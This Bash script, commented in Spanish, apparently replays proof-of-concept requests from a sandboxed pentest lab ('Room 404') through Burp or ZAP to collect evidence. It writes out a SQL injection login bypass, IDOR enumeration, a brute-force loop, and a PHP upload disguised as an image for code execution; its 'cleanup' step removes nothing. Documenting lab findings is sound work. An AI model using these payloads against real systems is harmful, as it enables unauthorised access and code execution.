#!/usr/bin/env bash
# =============================================================================
# replay_para_proxy.sh — Reenvía las PoC de Room 404 a través del proxy
# (Burp Suite o OWASP ZAP) para que queden en su historial y poder exportarlo.
#
# USO:
#   1. Abrí Burp Suite o ZAP. Confirmá que el proxy escucha en 127.0.0.1:8080
#      (Burp: Proxy > Proxy settings;  ZAP: Tools > Options > Local Proxies).
#   2. Corré este script EN TU MÁQUINA (la que alcanza la caja):
#        bash replay_para_proxy.sh
#   3. Mirá el historial llenarse (Burp: Proxy > HTTP history;  ZAP: History/Sites).
#   4. Exportá (ver instrucciones al final de este archivo).
#
# Nota: usa -k (ignora el cert del proxy) y -x (envía por el proxy).
# =============================================================================
set -u
PROXY="http://127.0.0.1:8080"
BASE="https://room404.iti922.tusandbox.com"
C=(curl -sk -x "$PROXY")   # curl base: silencioso, ignora TLS, por el proxy

echo "[*] Reenviando peticiones por $PROXY ..."

echo "[1] Recon: cabeceras y mapa"
"${C[@]}" -I "$BASE/" -o /dev/null
"${C[@]}" "$BASE/" -o /dev/null

echo "[2] V-01 SQLi login (baseline + bypass)"
"${C[@]}" -X POST "$BASE/login.php" \
  --data-urlencode "email=test@test.com" --data-urlencode "password=incorrecta123" -o /dev/null
"${C[@]}" -c /tmp/ck_admin.txt -X POST "$BASE/login.php" \
  --data-urlencode "email=' OR '1'='1' -- -" --data-urlencode "password=x" -o /dev/null
"${C[@]}" -b /tmp/ck_admin.txt "$BASE/index.php" -o /dev/null
"${C[@]}" -b /tmp/ck_admin.txt "$BASE/admin/index.php" -o /dev/null

echo "[3] Usuario normal + V-02 IDOR"
"${C[@]}" -X POST "$BASE/registro.php" \
  --data-urlencode "nombre=Test Uno" --data-urlencode "email=testuno@example.com" \
  --data-urlencode "password=Prueba123!" -o /dev/null
"${C[@]}" -c /tmp/ck_user.txt -X POST "$BASE/login.php" \
  --data-urlencode "email=testuno@example.com" --data-urlencode "password=Prueba123!" -o /dev/null
for i in 1 2 3; do "${C[@]}" -b /tmp/ck_user.txt "$BASE/ver_reserva.php?id=$i" -o /dev/null; done

echo "[4] V-04 Fuerza bruta + pass débil"
for i in $(seq 1 10); do "${C[@]}" -X POST "$BASE/login.php" \
  --data-urlencode "email=ana@mail.cr" --data-urlencode "password=incorrecta$i" -o /dev/null; done
"${C[@]}" -X POST "$BASE/registro.php" \
  --data-urlencode "nombre=Debil" --data-urlencode "email=debil$(date +%s)@example.com" \
  --data-urlencode "password=123" -o /dev/null

echo "[5] V-05/V-06 Upload -> RCE"
echo '<?php echo "RCE_POC_ROOM404_OK"; ?>' > /tmp/poc_room404.php
"${C[@]}" -b /tmp/ck_user.txt -X POST "$BASE/reservar.php" \
  -F "habitacion_id=1" -F "fecha_entrada=2026-12-20" -F "fecha_salida=2026-12-22" \
  -F "comprobante=@/tmp/poc_room404.php;type=image/png" -F "confirmar=1" -o /dev/null
"${C[@]}" "$BASE/uploads/poc_room404.php" -o /dev/null

echo "[6] V-03 Misconfig (cabeceras)"
"${C[@]}" -I "$BASE/" -o /dev/null

echo "[*] Listo. Revisá el historial del proxy y exportá."
echo "[*] Limpieza del webshell de prueba:"
"${C[@]}" "$BASE/uploads/poc_room404.php" -o /dev/null   # ultima lectura para evidencia

# =============================================================================
# CÓMO EXPORTAR
# -----------------------------------------------------------------------------
# BURP SUITE COMMUNITY:
#   Proxy > HTTP history > seleccioná las filas de room404 (Ctrl+A) >
#   clic derecho > "Save selected items" > guardá como:
#       evidencias/burp_zap/room404_burp_history.xml
#
# OWASP ZAP:
#   File > "Persist Session As..." (guarda room404.session) ó
#   Report > "Generate Report" (HTML). Guardá en evidencias/burp_zap/.
#   También: clic derecho en el sitio > "Save Raw" / exportar mensajes.
# =============================================================================
